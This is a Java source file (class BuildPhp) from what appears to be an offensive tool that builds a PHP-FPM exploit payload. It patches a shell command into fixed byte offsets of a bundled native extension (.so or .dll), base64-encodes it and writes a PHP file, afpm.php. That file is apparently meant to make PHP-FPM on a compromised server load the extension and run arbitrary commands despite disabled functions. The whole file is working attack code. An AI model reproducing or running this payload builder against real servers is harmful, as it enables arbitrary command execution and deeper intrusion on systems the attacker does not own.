package com.fpm;

import java.io.*;
import java.math.BigInteger;
import java.security.MessageDigest;
import java.security.NoSuchAlgorithmException;
import java.util.Arrays;
import java.util.Base64;
import java.util.HashMap;
import java.util.UUID;

public class BuildPhp {
    String os;
    String bin;
    String path;
    String fhost;
    private static final HashMap<String, Integer> EXT_INFO = new HashMap();
    static {
        EXT_INFO.put("ant_x86_so_start", 275);
        EXT_INFO.put("ant_x86_so_end", 504);
        EXT_INFO.put("ant_x64_so_start", 434);
        EXT_INFO.put("ant_x64_so_end", 665);
        EXT_INFO.put("ant_x86_dll_start", 1544);
        EXT_INFO.put("ant_x86_dll_end", 1683);
        EXT_INFO.put("ant_x64_dll_start", 1552);
        EXT_INFO.put("ant_x64_dll_end", 1691);
    }
    public BuildPhp(String os, String bin, String path,String host) {
        this.os = os;
        this.bin = bin;
        this.path = path;
        this.fhost = host;
    }
    public void build(){
        System.out.println("BuildPhp");
        String soFile = path + "." + md5(UUID.randomUUID().toString().getBytes());
        String cmdFile = path + "." + md5(UUID.randomUUID().toString().getBytes());
        String resultFile = path + "." + md5(UUID.randomUUID().toString().getBytes());
        System.out.println("soFile:" + soFile);
        System.out.println("cmdFile:" + cmdFile);
        System.out.println("resultFile:" + resultFile);
        Object[] hostAndPort = this.getHostAndPort();
        String host = hostAndPort[0].toString();
        int port = (int)hostAndPort[1];
        System.out.println("host:"+host);
        System.out.println("port:"+port);
        try {
            //2.设置extension
            String soBase64 = this.generateExt(cmdFile,resultFile);
            //3.build php
            String code = this.generatePhp(soBase64, soFile, cmdFile, resultFile, host, port);
            this.putFile(code);
        } catch (Exception e) {
            throw new RuntimeException(e);
        }
    }

    private Object[] getHostAndPort(){
        String host = "";
        int port = -1;
        if(this.fhost.startsWith("unix://")){
            host = this.fhost;
        } else if (this.fhost.contains(":")) {
            String[] split = this.fhost.trim().split(":");
            host = split[0];
            port = new Integer(split[1]);
        }
        return new Object[]{host,port};
    }

    private String generatePhp(String soBase64,String soFile,String cmdFile,String resultFile,String host,int port) throws Exception {
        InputStream inputStream = this.getClass().getClassLoader().getResourceAsStream("FPM.php");
        String code = new String(readInputStream(inputStream));
        code = code.replace("#{#so#}#",soBase64).replace("#{#soFile#}#",soFile).replace("#{#cmdFile#}#",cmdFile)
                .replace("#{#resultFile#}#",resultFile)
                .replace("#{#host#}#",host)
                .replace("#{#port#}#",String.valueOf(port));
        return code;

    }
    private String generateCmd(String cmdFile,String resultFile) {
        if (os.trim().equals("win")) {
            return "cmd /c " + cmdFile + " > " + resultFile;
        }
        return "bash " + cmdFile + " > " + resultFile;
    }
    private String md5(byte[] data) {
        byte[] ret = null;
        try {
            MessageDigest m = MessageDigest.getInstance("MD5");
            m.update(data, 0, data.length);
            ret = m.digest();

        } catch (NoSuchAlgorithmException e) {
            e.printStackTrace();
            System.exit(-1);
        }
        return String.format("%032x", new BigInteger(1, ret));
    }
    private byte[] readInputStream(InputStream inputStream) {
        byte[] temp = new byte[5120];
        int readOneNum = 0;
        ByteArrayOutputStream bos = new ByteArrayOutputStream();

        try {
            while((readOneNum = inputStream.read(temp)) != -1) {
                bos.write(temp, 0, readOneNum);
            }
        } catch (Exception e) {
            e.printStackTrace();
            System.exit(-1);
        }

        return bos.toByteArray();
    }
    private String generateExt(String cmdFile, String resultFile) throws Exception {
        String cmd = this.generateCmd( cmdFile,resultFile);

        String suffix = "so";
        if(this.os.trim().toLowerCase().equals("win")){
            suffix = "dll";
        }
        int start = EXT_INFO.get(String.format("ant_x%s_%s_start", this.bin, suffix));
        int end = EXT_INFO.get(String.format("ant_x%s_%s_end", this.bin, suffix));
        InputStream inputStream = this.getClass().getClassLoader().getResourceAsStream(String.format("ant_x%s.%s", this.bin, suffix));
        int cmdLen = end - start;
        byte[] so = readInputStream(inputStream);
        inputStream.close();
        ByteArrayOutputStream outputStream = new ByteArrayOutputStream();
        byte[] _cmd = cmd.getBytes();
        byte[] temp = new byte[cmdLen - _cmd.length];
        Arrays.fill(temp, (byte)32);
        so[end] = 0;
        outputStream.write(so, 0, start);
        outputStream.write(_cmd, 0, _cmd.length);
        outputStream.write(temp, 0, temp.length);
        outputStream.write(so, end, so.length - end);

        return Base64.getEncoder().encodeToString(outputStream.toByteArray());
    }
    private void putFile(String code) throws IOException {
        File file = new File("afpm.php");
        new FileOutputStream(file).write(code.getBytes());
        System.out.println("put file:" + file.getAbsolutePath());

    }
}
